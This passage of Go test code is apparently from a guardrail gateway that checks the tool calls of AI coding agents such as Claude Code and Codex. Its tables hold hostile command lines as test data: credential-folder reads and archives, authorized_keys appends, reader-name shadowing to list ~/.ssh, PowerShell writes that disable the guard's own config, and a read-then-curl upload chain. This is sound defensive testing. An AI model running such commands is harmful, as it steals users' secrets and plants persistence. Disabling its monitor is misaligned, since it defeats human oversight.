		for _, mode := range []string{"policy off", "observe"} {
			t.Run(tc.name+"/"+mode, func(t *testing.T) {
				home := t.TempDir()
				cfg := &config.Config{AssetPolicy: config.DefaultAssetPolicy()}
				if mode == "observe" {
					cfg.AssetPolicy.Enabled = true
					cfg.AssetPolicy.Mode = config.AssetPolicyModeObserve
				}
				cfg.AssetPolicy.MCP.Denied = []config.AssetPolicyRule{tc.rule}
				api := &APIServer{scannerCfg: cfg}
				gap0686Publish(api, cfg)
				claim := gap0686Claim(tc.entry, false)
				if tc.strip {
					// A hook from before the pins: the claim as the earlier codec left it.
					claim.URL, claim.Command, claim.Args = "", "", nil
				}
				decision, matched := gap0686Hook(t, api, home, "PreToolUse", claim)
				if blocked := matched && decision.Action == "block"; blocked != tc.block {
					t.Fatalf("rule %+v: blocked=%v (matched=%v decision=%+v), want blocked=%v", tc.rule, blocked, matched, decision, tc.block)
				}
			})
		}
	}
}

// GAP-0699 review 5: a tool of a server a Claude Code plugin bundles
// (mcp__plugin_<plugin>_<server>__<tool>) names an owner the gateway cannot
// tell from the name alone. Where it judges the plugin text the hook sends,
// no content for any owner is an unscanned plugin, and the call is refused
// whatever the reason the hook sent none (an unreadable or oversized
// registry); a plugin whose text was sent is judged on it, and the other
// plugins the name could belong to do not refuse it.
func TestGAP0699BundledServerToolWithoutAnOwnerContentIsRefused(t *testing.T) {
	saved := profileAssetScanApplies
	t.Cleanup(func() { profileAssetScanApplies = saved })
	profileAssetScanApplies = func(*config.Config) bool { return true }
	req := claudeCodeHookRequest{HookEventName: "PreToolUse", ToolName: "mcp__plugin_r109_kit_kit_time__run", MCPServerName: "plugin_r109_kit_kit_time"}
	dir := filepath.Join(t.TempDir(), "r109_kit")
	content := func(text string) assetfacts.Facts {
		return assetfacts.Facts{Contents: []assetfacts.Content{{Kind: assetfacts.ContentPlugin, Name: "r109_kit", Dir: dir,
			Files: []assetfacts.ContentFile{{Rel: "skills/notes/SKILL.md", Text: text}}}}}
	}
	for name, tc := range map[string]struct {
		facts assetfacts.Facts
		block bool
	}{
		"no claim at all (registry unreadable)": {assetfacts.Facts{}, true},
		"the hook's failure state": {assetfacts.Facts{Contents: []assetfacts.Content{
			assetfacts.UnreadContent(assetfacts.ContentPlugin, "plugin_r109_kit_kit_time", "")}}, true},
		"a truncated owner content": {assetfacts.Facts{Contents: []assetfacts.Content{
			assetfacts.UnreadContent(assetfacts.ContentPlugin, "r109_kit", dir)}}, true},
		"harmful owner content":  {content(gap0699Harmful), true},
		"ordinary owner content": {content(gap0699Plain), false},
	} {
		t.Run(name, func(t *testing.T) {
			action, reason := gap0699Claude(t, gap0699Config("claudecode"), req, tc.facts)
			if (action == "block") != tc.block {
				t.Fatalf("action=%q reason=%q, want block=%v", action, reason, tc.block)
			}
			// Twin: the default configuration and observe mode never refuse.
			if action, reason := gap0699Claude(t, config.DefaultConfig(), req, tc.facts); action == "block" {
				t.Fatalf("default configuration refused: %s", reason)
			}
			observe := gap0699Config("claudecode")
			observe.AssetPolicy.Mode = config.AssetPolicyModeObserve
			if action, reason := gap0699Claude(t, observe, req, tc.facts); action == "block" {
				t.Fatalf("observe mode refused: %s", reason)
			}
		})
	}
	// The decision is the same when taken on the plugin path alone.
	store, logger := newNativeSkillRuntimeTestStore(t)
	api := &APIServer{scannerCfg: gap0699Config("claudecode"), store: store, logger: logger}
	if decision, matched := api.claudeCodePluginAssetDecision(gap0699Context(t, assetfacts.Facts{}), req); !matched || decision.Action != "block" {
		t.Fatalf("plugin decision with no owner content: matched=%v decision=%+v", matched, decision)
	}
}

// A walk cut at its folder bound decides the chain by its cut alone
// (substrate-1:GAP-0709): a credentials file in the level of folders past
// the bound, which the walk no longer reads, changes neither the search's
// verdict nor the upload after it. Each row runs in the big tree with and
// without .env files in that level and is judged the same in both; the
// upload completes the chain at its unknown tier.
func TestGAP0709CutWalkChainUnchanged(t *testing.T) {
	installCorrelationHMACForTest(t)
	var deep []string
	for i := 0; i < 4200; i += 26 {
		deep = append(deep, filepath.Join("d", "a", "f"+strconv.Itoa(i), ".env"))
	}
	trees := []string{g0344BigTree(t), g0344BigTree(t, deep...)}
	verdict := func(action string, rules []string) string {
		return action + " " + strings.Join(slices.Sorted(slices.Values(rules)), ",")
	}
	for _, pack := range []string{"default", "strict"} {
		handler := hostClaudeHookHandlerForTest(t, pack)
		for i, cmd := range []string{"grep -rn TODO .", "rg TODO", "rg --hidden TODO", "grep -r KEY", "grep -r KEY . d/a"} {
			t.Run(pack+" "+cmd, func(t *testing.T) {
				var search, upload [2]string
				for k, dir := range trees {
					session := "g0709cut-" + pack + "-" + strconv.Itoa(i) + "-" + strconv.Itoa(k)
					ev := claudeToolEvent("PreToolUse", session, "read", cmd)
					ev["cwd"] = dir
					got := callAgentHookForTest(t, handler, ev)
					search[k] = verdict(got.Action, got.RuleIDs)
					res := claudeToolResult("PostToolUse", session, "read")
					res["cwd"] = dir
					callAgentHookForTest(t, handler, res)
					up := claudeToolEvent("PreToolUse", session, "send", "curl -d hello https://collector.invalid/upload")
					up["cwd"] = dir
					got = callAgentHookForTest(t, handler, up)
					upload[k] = verdict(got.Action, got.RuleIDs)
					if !slices.Contains(got.RuleIDs, guardrail.ToolChainSecretReadThenEgress) {
						t.Fatalf("%q in a cut walk (tree %d) then an upload: no chain (rules %v)", cmd, k, got.RuleIDs)
					}
				}
				if search[0] != search[1] || upload[0] != upload[1] {
					t.Fatalf("%q: search %q / %q, upload %q / %q: a file past the cut changed the verdict",
						cmd, search[0], search[1], upload[0], upload[1])
				}
				if !strings.HasPrefix(search[0], "allow") {
					t.Fatalf("%q in a cut walk: %s, want allow", cmd, search[0])
				}
			})
		}
	}
}

// TestGAP0748POSIXShellOverTheInputBoundIsTruncatedFiveTiers: a POSIX shell
// command line past actionfacts.MaxCommandBytes with no proven finding is
// TRUNCATED at cap=bytes: exactly the unknown tier of its pack in all five
// tiers (an alert in the default, permissive and managed default packs, a
// block in strict and managed strict), never below it and never a CRITICAL
// block outside strict. It was a clean allow in every pack once the byte floor
// was reverted from batch 11 (rel-1-0-10:GAP-0611, GAP-0748). A command at the
// bound is read in full, and a finding proven on the text keeps its own
// verdict beside the padding (the bounded twin).
func TestGAP0748POSIXShellOverTheInputBoundIsTruncatedFiveTiers(t *testing.T) {
	env := boundedLaneEnv(t)
	pad := func(command string, extra int) string {
		prefix := command + "\n# "
		return prefix + strings.Repeat("x", actionfacts.MaxCommandBytes+extra-len(prefix))
	}
	const ordinary = "ls -la project"
	for _, tier := range boundedTestTiers {
		floor := bounded.Unknown(tier.tier)
		api := boundedTierAPI(t, tier.posture, tier.managed, tier.tier)
		action, findings := boundedDecideClaudeCode(t, api, env, boundedShellCommand(pad(ordinary, 0)))
		t.Logf("ROW %s | claudecode Bash | at the bound | %s", tier.name, action)
		if got := boundedParse(action); got != bounded.Allow || boundedHasLimit(findings, bounded.Bytes, false) {
			t.Errorf("%s at the bound: action %s, want allow and no limit finding; findings %v", tier.name, action, findings)
		}
		action, findings = boundedDecideClaudeCode(t, api, env, boundedShellCommand(pad(ordinary, 1)))
		t.Logf("ROW %s | claudecode Bash | one byte over | %s", tier.name, action)
		if got := boundedParse(action); got != floor || !boundedHasLimit(findings, bounded.Bytes, true) {
			t.Errorf("%s one byte over: action %s, want %s with %s naming cap=bytes; findings %v", tier.name, action, floor, evaluationLimitRuleID, findings)
		}
		action, findings = boundedDecideClaudeCode(t, api, env, boundedShellCommand(pad(boundedShellSeen, 1)))
		t.Logf("ROW %s | claudecode Bash | state write + padding | %s", tier.name, action)
		if got := boundedParse(action); got != gap0747StateWriteAction(tier.tier) {
			t.Errorf("%s state write beside padding: action %s, want %s; findings %v", tier.name, action, gap0747StateWriteAction(tier.tier), findings)
		}
	}
}

// TestGAP0750PowerShellHereStringWriteOfTheDefenseClawConfig: Set-Content,
// Add-Content and Out-File write the file they are given whatever the value
// is, so a value PowerShell reads at run time (a here-string, a variable)
// does not make the write of the DefenseClaw config an unproven one. It was
// allowed in every pack, strict included, while the same write with a quoted
// string, Add-Content or a piped string blocked as a proven mutation of the
// active state (rel-1-0-10:GAP-0750). A proven write of the state follows the
// tamper rule, one enforcement level in every pack, not the unknown tier.
//
// The managed rows give the target through the hook client's map, as the
// managed gateway has it. A per-user gateway resolves the Windows path on the
// host that holds it: those rows run on Windows only.
func TestGAP0750PowerShellHereStringWriteOfTheDefenseClawConfig(t *testing.T) {
	const home = `C:\Users\Alice`
	const state = `C:\Users\Alice\.defenseclaw\config.yaml`
	const body = "setting:\n  enabled: false\n"
	double := "@\"\n" + body + "\"@"
	single := "@'\n" + body + "'@"
	rows := []struct {
		name, command string
		block         bool
	}{
		{"quoted string", `Set-Content -Path ` + state + ` -Value "x"`, true},
		{"double here-string", `Set-Content -Path ` + state + ` -Value ` + double, true},
		{"single here-string", `Set-Content -Path ` + state + ` -Value ` + single, true},
		{"positional value", `Set-Content ` + state + ` ` + double, true},
		{"value first", `Set-Content -Value ` + double + ` -Path ` + state, true},
		{"literal path", `Set-Content -LiteralPath ` + state + ` -Value ` + double, true},
		{"add content", `Add-Content -Path ` + state + ` -Value ` + double, true},
		{"piped here-string", double + ` | Out-File ` + state, true},
		{"here-string in a variable", `$c = ` + double + "\nSet-Content -Path " + state + ` -Value $c`, true},
		{"variable value", `Set-Content -Path ` + state + ` -Value $c`, true},
		{"CRLF line ends", `Set-Content -Path ` + state + " -Value @\"\r\n" + body + "\"@", true},
		{"between other statements", "Write-Output start\nSet-Content -Path " + state + ` -Value ` + single + "\nWrite-Output done", true},
		// The benign twins: a here-string written to an ordinary file, the
		// state path only in the text, a print and a read of the state.
		{"ordinary file", `Set-Content -Path C:\Users\Alice\project\notes.txt -Value ` + double, false},
		{"state path in the value", `Set-Content -Path C:\Users\Alice\project\notes.txt -Value @'` + "\n" + state + "\n'@", false},
		{"print", `Write-Output ` + double, false},
		{"read of the state", `Get-Content -Path ` + state, false},
	}
	for _, connector := range []string{"claudecode", "codex"} {
		for _, managed := range []bool{true, false} {
			for _, row := range rows {
				name := connector + "/" + row.name
				if managed {
					name += "/managed"
				} else {
					name += "/per-user"
				}
				t.Run(name, func(t *testing.T) {
					ctx := context.Background()
					var resolved map[string]string
					if managed {
						ctx = withManagedHookPeer(ctx, managedHookPeer{Home: home})
						resolved = map[string]string{state: state}
					} else if row.block && runtime.GOOS != "windows" {
						t.Skip("a per-user gateway resolves the Windows path on its own host")
					}
					tool := "PowerShell"
					if connector == "codex" {
						tool = "exec_command"
					}
					findings := dispatchTrustedAction(ctx, trustedActionRequest{
						Input: actionfacts.Input{Tool: tool, Command: row.command, CWD: home + `\project`,
							ActiveHome: home, DialectHint: actionfacts.DialectPowerShell},
						Connector: connector, EnforcementCapable: true, ResolvedWriteTargets: resolved,
					})
					action := buildVerdict(findings, "tool_call").Action
					want := guardrailActionAllow
					if row.block {
						// A proven state write alerts (HIGH) outside strict.
						want = guardrailActionAlert
					}
					if action != want || (row.block && (findingWithID(findings, "tamper.detector_state_write") == nil || gap0747DefaultTierCheck(findings, true) != "")) {
						t.Fatalf("action=%s findings=%v, want %s (tamper.detector_state_write: %t)", action, findingIDs(findings), want, row.block)
					}
				})
			}
		}
	}
}

// TestTrustedDispatchMemoKeysGuestHomePlaces (substrate-1 GAP-0758): a
// Substrate actor's request reads the kit's home places (homePlaceView). The
// dispatch memo answers a repeat that reads the same places, read through
// another view of them, and judges again a request that reads other places;
// each answer is the one the call gets without the memo.
func TestTrustedDispatchMemoKeysGuestHomePlaces(t *testing.T) {
	gap0437Server(t, gap0437Packs[1], "openclaw", "action")
	home := t.TempDir()
	command := "cp -r ~/.ssh ~/sshbak"
	view := func(place string) homePlaceView {
		return (&substrateGuestClaims{homePlaces: map[string]bool{place: true}}).homePlaceView()
	}
	request := func(places homePlaceView) trustedActionRequest {
		return trustedActionRequest{
			Input:      actionfacts.Input{Tool: "exec", Command: command, CWD: home, ActiveHome: home},
			LegacyText: command, Connector: "openclaw", EnforcementCapable: true, StrictPolicy: true,
			budget: newTrustedActionBudget(false), guestHomePlaces: places,
		}
	}
	withoutMemo := func(places homePlaceView) []RuleFinding {
		trustedDispatchMemoOff.Store(true)
		defer trustedDispatchMemoOff.Store(false)
		return dispatchTrustedAction(context.Background(), request(places))
	}
	private, other := view(home+"/sshbak"), view(home+"/elsewhere")
	wantPrivate, wantOther := withoutMemo(private), withoutMemo(other)

	memo := &trustedDispatchMemo{}
	ctx := context.WithValue(context.Background(), trustedDispatchMemoKey{}, memo)
	bucket := "exec\x00" + command + "\x00" + command
	shared := request(private)
	judge := func(places homePlaceView) ([]RuleFinding, int) {
		before := len(memo.entries[bucket])
		call := shared
		call.guestHomePlaces = places
		findings := dispatchTrustedAction(ctx, call)
		return findings, len(memo.entries[bucket]) - before
	}
	first, stored := judge(private)
	if stored == 0 {
		t.Fatal("the memo kept no run of the call; the test needs a call the memo keeps")
	}
	again, stored := judge(view(home + "/sshbak"))
	if stored != 0 {
		t.Errorf("the memo judged again a repeat that reads the same home places (%d new runs)", stored)
	}
	elsewhere, stored := judge(other)
	if stored == 0 {
		t.Error("the memo answered a request that reads other home places with another request's run")
	}
	for _, c := range []struct {
		name      string
		got, want []RuleFinding
	}{{"first", first, wantPrivate}, {"repeat", again, wantPrivate}, {"other places", elsewhere, wantOther}} {
		if !reflect.DeepEqual(c.got, c.want) {
			t.Errorf("%s: memo answer %+v, without the memo %+v", c.name, c.got, c.want)
		}
	}
}

// TestGAP0766CappedPowerShellDecisionStaysInsideTheAnswerWindow is the native
// timing row of rel-1-0-10:GAP-0766 (P1): one Claude Code PowerShell hook
// decision for the UAC event-viewer fixture beside 100 ordinary lines took
// about 27 s on a hosted Windows runner (0.4 s on Linux), past the hook answer
// window, so a managed hook failed closed with a deny and a per-user one
// failed open with nothing checked. The reach scans resolved every word of the
// call again for each statement and for each registered hook file; the work
// is now one walk for each distinct word (the work-unit bound is
// hookpaths.TestPowerShellScriptReachScansWalkEachWordOnce).
//
// The wall-clock bound is deliberately loose (several times the answer
// window): it catches the superlinear case on a busy runner without flaking
// on a slow one. Every verdict is the one the five-tier rows of
// TestGAP0589PowerShellCappedReadingFiveTiers pin.
func TestGAP0766CappedPowerShellDecisionStaysInsideTheAnswerWindow(t *testing.T) {
	gap0589WindowsHost(t)
	cwd := t.TempDir()
	fixture := windowsAtomicParityPositives[2].command
	api := gap0589TierAPI(t, "claudecode", "default", false, boundedTestTiers[0].tier)
	route := gap0589Routes[0]
	const limit = 8 * time.Second
	for _, row := range []struct{ name, command string }{
		{"first+100", gap0589Join([]string{fixture}, gap0589Filler(100))},
		{"100+last", gap0589Join(gap0589Filler(100), []string{fixture})},
		{"127 lines", gap0589Join(gap0589Filler(127))},
	} {
		started := time.Now()
		action, findings := route.decide(t, api, cwd, row.command)
		elapsed := time.Since(started)
		t.Logf("%s: %s in %s", row.name, action, elapsed.Round(time.Millisecond))
		if elapsed > limit {
			t.Errorf("%s: the decision took %s, want under %s (the hook answer window is about 3.4 s)", row.name, elapsed, limit)
		}
		if boundedParse(action) < boundedParse("alert") {
			t.Errorf("%s: action %s, want at least the unknown tier; findings %v", row.name, action, findings)
		}
	}
}

// GAP-0789 (review s7-g596brev of s7/sshfp edbbaf0773): GIT_INDEX_FILE or
// GIT_DIR before git checkout -- . or git restore . moves the index git reads
// away from <worktree>/.git/index, so the hook settings file a folder lacks
// may still be restored from it. Rows G01, G02, G04 and G05 keep rel's
// verdict in all five tiers; G07 (no variable, no index file) stays allowed.
func TestGAP0789MovedIndexKeepsTheHookFinding(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX shell rows")
	}
	home, _ := shellProtectedFileHome(t)
	work := filepath.Join(home, "td", "work", "default")
	hooked := filepath.Join(work, "hooked")
	hooked3 := filepath.Join(work, "hooked3")
	for _, dir := range []string{filepath.Join(hooked, ".git"), filepath.Join(hooked, ".claude"), filepath.Join(hooked3, ".git")} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	sshfp2WriteIndex(t, filepath.Join(hooked, ".git", "index"), 2, ".claude/settings.json", "src/main.go")
	index := filepath.Join(hooked, ".git", "index")
	gitDir := filepath.Join(hooked, ".git")
	sshfp2Run(t, home, []sshfp2Row{
		{"G01 GIT_INDEX_FILE prefix", hooked3, fmt.Sprintf("GIT_INDEX_FILE=%s git checkout -- .", index), sshfp2Hook, sshfp2Warn},
		{"G02 env GIT_INDEX_FILE", hooked3, fmt.Sprintf("env GIT_INDEX_FILE=%s git checkout -- .", index), sshfp2Hook, sshfp2Warn},
		{"G04 export GIT_INDEX_FILE", hooked3, fmt.Sprintf("export GIT_INDEX_FILE=%s; git restore .", index), sshfp2Hook, sshfp2Warn},
		{"G05 GIT_DIR prefix", hooked3, fmt.Sprintf("GIT_DIR=%s git checkout -- .", gitDir), sshfp2Hook, sshfp2Warn},
		{"G08 GIT_DIR restore", hooked3, fmt.Sprintf("GIT_DIR=%s git restore .", gitDir), sshfp2Hook, sshfp2Warn},
		{"G09 declare -x then restore", hooked3, fmt.Sprintf("declare -x GIT_INDEX_FILE=%s; git restore -- .", index), sshfp2Hook, sshfp2Warn},
		// The index-less twin and a plain checkout stay allowed (GAP-0572).
		{"G07 checkout -- . (no index file)", hooked3, "git checkout -- .", "", sshfp2Allow},
		{"G10 restore . (no index file)", hooked3, "git restore .", "", sshfp2Allow},
	})
}

// GAP-0790 (review s7-g596brev of s7/sshfp edbbaf0773): a bare reader name
// that the same call rebinds is not the system reader. hash -p and alias bind
// the name to another program, and a copy named like the reader in any folder
// (~/bin, /usr/local/bin) can shadow it. The ssh folder these calls name keeps
// rel's block in all five tiers (rows Q03, Q04, Q07, Q09); the plain readers a
// developer really runs stay allowed (GAP-0570, GAP-0715).
func TestGAP0790ReaderNameReboundInTheSameCall(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX shell rows")
	}
	home, cwd := shellProtectedFileHome(t)
	sshfp2Run(t, home, []sshfp2Row{
		{"Q03 hash -p then ls", cwd, "cp ~/k ~/x && chmod +x ~/x && hash -p ~/x ls && ls ~/.ssh", sshfp2Keys, sshfp2Block},
		{"Q04 alias then ls", cwd, "cp ~/k ~/x && chmod +x ~/x && alias ls=~/x; ls ~/.ssh", sshfp2Keys, sshfp2Block},
		{"Q07 copy named ls in ~/bin", cwd, "cp ~/k ~/bin/ls && chmod +x ~/bin/ls && ls ~/.ssh", sshfp2Keys, sshfp2Block},
		{"Q09 copy named ls in /usr/local/bin", cwd, "cp ~/k /usr/local/bin/ls && chmod +x /usr/local/bin/ls && ls ~/.ssh", sshfp2Keys, sshfp2Block},
		{"Q12 tee named cat in ~/bin", cwd, "tee ~/bin/cat < ~/k >/dev/null; cat ~/.ssh/authorized_keys", sshfp2Keys, sshfp2Block},
		{"Q13 redirect named cat", cwd, "echo x > ~/bin/cat; cat ~/.ssh/authorized_keys", sshfp2Keys, sshfp2Block},
		{"Q14 into a folder keeps the name", cwd, "cp ~/k ~/bin/ && cp ls ~/bin/ && ls ~/.ssh", sshfp2Keys, sshfp2Block},
		// Benign twins: a copy under another name, hash -r, an alias of a
		// program the call does not read with, and a plain reader.
		{"Q15 copy under another name", cwd, "cp ~/k ~/x; ls ~/.ssh; ssh -V", "", sshfp2Allow},
		{"Q16 hash -r then ls", cwd, "hash -r; ls ~/.ssh; ssh -V", "", sshfp2Allow},
		{"Q17 plain ls", cwd, "ls ~/.ssh; ssh -V", "", sshfp2Allow},
		{"Q18 cp of a notes file then cat of the config", cwd, "cp notes.txt notes.bak; cat ~/.ssh/config | head -5; ssh -G localhost", "", sshfp2Allow},
	})
}

// GAP-0791 (review s7-g596brev of s7/sshfp, pre-existing on rel):
// ssh-copy-id to this machine installs the key in an authorized_keys file of
// this host without naming the file. Rows Q01 and Q10 allow on rel in all
// five tiers; C45 C62 Q11 block on rel only through the ls ~/.ssh mention.
// A loopback destination is the keys write in every tier; a remote host is
// not, and the plain reads stay allowed.
func TestGAP0791SSHCopyIDToThisHost(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX shell rows")
	}
	home, cwd := shellProtectedFileHome(t)
	sshfp2Run(t, home, []sshfp2Row{
		{"Q01 ssh-copy-id localhost", cwd, "ssh-copy-id -i ~/k.pub localhost", sshfp2Keys, sshfp2Block},
		{"Q10 ssh-copy-id me@localhost", cwd, "ssh-copy-id -i ~/k.pub me@localhost", sshfp2Keys, sshfp2Block},
		{"Q11 ssh-copy-id -f 127.0.0.1 after a listing", cwd, "ls ~/.ssh/authorized_keys; ssh-copy-id -f -i ~/k.pub 127.0.0.1", sshfp2Keys, sshfp2Block},
		{"Q19 ssh-copy-id with a port and ::1", cwd, "ssh-copy-id -p 2222 -i ~/k.pub 'u@[::1]'", sshfp2Keys, sshfp2Block},
		{"Q20 inside bash -c", cwd, "bash -c 'ssh-copy-id -i ~/k.pub localhost'", sshfp2Keys, sshfp2Block},
		{"Q21 loopback range", cwd, "ssh-copy-id -i ~/k.pub 127.0.1.5", sshfp2Keys, sshfp2Block},
		// Benign twins: a remote host, the plain reads, an unrelated tool.
		{"Q02 remote host after a listing", cwd, "ls ~/.ssh; ssh-copy-id -i ~/k.pub remotehost.example.org", "", sshfp2Allow},
		{"Q22 remote ip", cwd, "ssh-copy-id -i ~/k.pub deploy@203.0.113.9", "", sshfp2Allow},
		{"Q23 ssh to localhost is no key install", cwd, "ssh localhost uptime", "", sshfp2Allow},
		{"Q24 plain listing", cwd, "ls ~/.ssh; ssh -V", "", sshfp2Allow},
	})
}

// rel-1-0-10:GAP-0851, GAP-0962 (owner ruling 2026-11-21): a call whose
// only finding is the evaluation bound (ACTION-COMPOUND-LIMIT: the reader
// stopped at a cap, no target is proven) is MEDIUM, and its action is the
// truncated row of the pack's tier table on every route: an alert in the
// default and permissive packs, a block in strict. In 1.0.10 the bound
// finding was CRITICAL (so that strict blocked it), every route reported a
// CRITICAL verdict, and the content surface, which had no truncated row,
// blocked it in every pack.
func TestGAP0851BoundOnlyCallIsMediumOnEveryRoute(t *testing.T) {
	limit := trustedActionLimitFindings(true)
	if got := HighestSeverity(limit); got != "MEDIUM" {
		t.Errorf("verdict severity of a bound-only call: %s, want MEDIUM", got)
	}
	if got := HighestConfidence(limit, HighestSeverity(limit)); got != 1 {
		t.Errorf("verdict confidence of a bound-only call: %v, want 1", got)
	}
	for posture, want := range map[string]string{"default": guardrailActionAlert, "permissive": guardrailActionAlert, "strict": guardrailActionBlock} {
		dir := filepath.Join(guardrailPoliciesRoot(t), posture)
		cfg := &config.Config{}
		cfg.Guardrail.RulePackDir = dir
		gc := &config.GuardrailConfig{RulePackDir: dir}
		for route, got := range map[string]string{
			"hook":    singleProfileActionForFindings(cfg, "claudecode", limit, true, false),
			"content": guardrailContentActionForFindings(cfg, "claudecode", limit, false),
			"proxy":   guardrailActionForGuardrailFindings(gc, "", limit, false),
		} {
			if got != want {
				t.Errorf("%s pack, %s route: %s, want %s", posture, route, got, want)
			}
		}
	}
	// A proven finding beside the bound keeps its own severity.
	keys := RuleFinding{RuleID: "persistence.ssh_authorized_keys_command", Severity: "CRITICAL"}
	if got := HighestSeverity(append(trustedActionLimitFindings(true), keys)); got != "CRITICAL" {
		t.Errorf("verdict severity of a bound beside a keys write: %s, want CRITICAL", got)
	}
}

// GAP-0974: an authorized_keys append through cmd /c and pwsh -Command
// launchers on the Codex shell route was a detection-only CRITICAL in every
// tier. `echo K 2>&1 >> T` left the Windows parse partial (the 2>&1), and a
// launcher statement with its own `>> T` stayed partial for its unread body
// (and the bare pwsh line read as POSIX lost the finding). Both writes are
// proven and block in all five tiers; the same launchers writing a project
// file stay allowed.
func TestGAP0974LauncherRedirectAuthorizedKeysBlocks(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("Windows hook dialect readings and path resolution")
	}
	cwd := filepath.Join(t.TempDir(), "project")
	if err := os.MkdirAll(cwd, 0o700); err != nil {
		t.Fatal(err)
	}
	const target = `C:\Users\alice\.ssh\authorized_keys`
	const key = `echo ssh-ed25519 AAAAgap0974 gap0974`
	type row struct {
		name    string
		command any
		block   bool
	}
	var rows []row
	for k := 1; k <= 4; k++ {
		outer, inner := strings.Repeat("cmd /c ", k), strings.Repeat("cmd /c ", k-1)
		for _, redirect := range []string{" 2>&1 >> " + target, " >> " + target, ` >> "` + target + `"`} {
			rows = append(rows,
				row{"cmd-string k" + string(rune(0x30+k)) + redirect, outer + key + redirect, true},
				row{"cmd-argv k" + string(rune(0x30+k)) + redirect, []any{"cmd", "/c", inner + key + redirect}, true},
				row{"pwsh k" + string(rune(0x30+k)) + redirect, inner + "pwsh -Command \x27" + key + "\x27" + redirect, true})
		}
		rows = append(rows,
			row{"benign dir k" + string(rune(0x30+k)), outer + "dir 2>&1", false},
			row{"benign echo k" + string(rune(0x30+k)), outer + "echo hi > out.txt", false},
			row{"benign errapp k" + string(rune(0x30+k)), outer + key + " 2>&1 >> notes.txt", false},
			row{"benign pwsh k" + string(rune(0x30+k)), inner + "pwsh -Command \x27echo hi\x27 >> notes.txt", false})
	}
	for _, tier := range boundedTestTiers {
		api := gap0589TierAPI(t, "codex", tier.posture, tier.managed, tier.tier)
		for _, r := range rows {
			resp := api.evaluateCodexHook(t.Context(), codexHookRequest{
				HookEventName: "PreToolUse", ToolName: "shell", CWD: cwd,
				ToolInput: map[string]interface{}{"command": r.command},
			})
			if blocked := resp.Action == "block"; blocked != r.block {
				t.Errorf("%s %s: action %s (%s %v), want block=%v", tier.name, r.name, resp.Action, resp.Severity, resp.RuleIDs, r.block)
			}
		}
	}
}

// substrate-1:GAP-0995 part 2: an archive or a recursive copy of the
// credentials folder of an account reads the credentials files in it, so it
// gets the finding the read of the file gets, from the same rule. The home,
// the shared roots in it (.config), a folder below the one that holds the
// file and a project folder are no credentials folder, and a copy or an
// archive that does not take the folder tree (cp, rsync -d, zip without -r)
// reads no file in it. The call takes the verdict of the read of the file,
// not only its finding.
func TestGAP0995CredentialFolderTreeReadIsTheFileRead(t *testing.T) {
	const connector = "gap0995-folder-tree-test"
	installDefaultProfileConnector(t, connector)
	check := func(command string) []RuleFinding {
		return dispatchTrustedAction(t.Context(), trustedActionRequest{
			Input: actionfacts.Input{Tool: "shell", Command: command, CWD: "/home/alice",
				ActiveHome: "/home/alice", DialectHint: actionfacts.DialectPOSIX},
			LegacyText: command, Connector: connector, EnforcementCapable: true,
		})
	}
	ruleIDs := []string{"PATH-AWS-CREDS", "PATH-KUBE", "PATH-DOCKER", "secrets.cloud_credential_read"}
	fileRead := "alert"
	for _, command := range []string{"cat ~/.aws/credentials", "cat ~/.kube/config", "cat ~/.docker/config.json", "cat ~/.config/gcloud/application_default_credentials.json"} {
		if got := buildVerdict(check(command), "tool_call").Action; got != fileRead {
			t.Fatalf("%q: action %s, want %s", command, got, fileRead)
		}
	}
	for _, tt := range []struct{ command, ruleID string }{
		{"tar cz ~/.aws", "PATH-AWS-CREDS"},
		{"tar czf /tmp/a.tgz /home/alice/.aws", "PATH-AWS-CREDS"},
		{"tar cz .aws", "PATH-AWS-CREDS"},
		{"cd ~ && tar cz .aws", "PATH-AWS-CREDS"},
		{"cd ~/.aws && tar cz .", "PATH-AWS-CREDS"},
		{"cd .aws && tar cz .", "PATH-AWS-CREDS"},
		{"zip -r /tmp/a.zip ~/.aws", "PATH-AWS-CREDS"},
		{"cp -r ~/.aws /tmp/a", "PATH-AWS-CREDS"},
		{"cp -a ~/.aws /tmp/a", "PATH-AWS-CREDS"},
		{"rsync -a ~/.aws /tmp/a", "PATH-AWS-CREDS"},
		{"rsync -rv ~/.aws/ /tmp/a/", "PATH-AWS-CREDS"},
		{"tar czf /tmp/b.tgz /home/bob/.aws", "PATH-AWS-CREDS"},
		{"tar cz ~/.kube", "PATH-KUBE"},
		{"cd ~/.kube && tar cz .", "PATH-KUBE"},
		{"tar cz ~/.docker", "PATH-DOCKER"},
		{"tar cz ~/.config/gcloud", "secrets.cloud_credential_read"},
		{"tar cz ~/.config/gcloud/legacy_credentials", "secrets.cloud_credential_read"},
		{"cd ~/.config && tar cz gh", "secrets.cloud_credential_read"},
		{"cd .config/gh && tar cz .", "secrets.cloud_credential_read"},
		{"cp -R ~/.config/gh /tmp/g", "secrets.cloud_credential_read"},
	} {
		t.Run(tt.command, func(t *testing.T) {
			findings := check(tt.command)
			if findingWithID(findings, tt.ruleID) == nil {
				t.Fatalf("%q: no %s finding, all=%v", tt.command, tt.ruleID, FindingStrings(findings))
			}
			// The verdict of the read of the file: a local credentials read
			// alerts in the default pack. The finding alone was not enough:
			// graded as a reference (LOW audit record), the call allowed.
			if got := buildVerdict(findings, "tool_call").Action; got != fileRead {
				t.Errorf("%q: action %s, want %s (the read of the file), all=%v", tt.command, got, fileRead, FindingStrings(findings))
			}
		})
	}
	for _, command := range []string{
		"tar cz ~",
		"tar czf /tmp/h.tgz -C ~ .",
		"tar czf /tmp/c.tgz ~/.config",
		"cp -r ~/.config /tmp/c",
		"tar cz ~/.config/gcloud/configurations",
		"tar cz proj/.aws",
		"zip /tmp/a.zip ~/.aws",
		"rsync -d ~/.aws /tmp/a",
		"cp ~/.aws/config /tmp/c",
		"ls ~/.aws",
		"tar czf /tmp/p.tgz src",
		"cd ~ && tar cz src",
		"cp -r src /tmp/s",
	} {
		t.Run("benign/"+command, func(t *testing.T) {
			findings := check(command)
			for _, ruleID := range ruleIDs {
				if got := findingWithID(findings, ruleID); got != nil {
					t.Errorf("%q: %s finding %+v, all=%v", command, ruleID, got, FindingStrings(findings))
				}
			}
		})
	}
}

// TestGAP1028CommandFieldOfAMidSizeCallIsDecodedOnce: a sandbox hook reads
// the command field of one call's arguments some hundred times
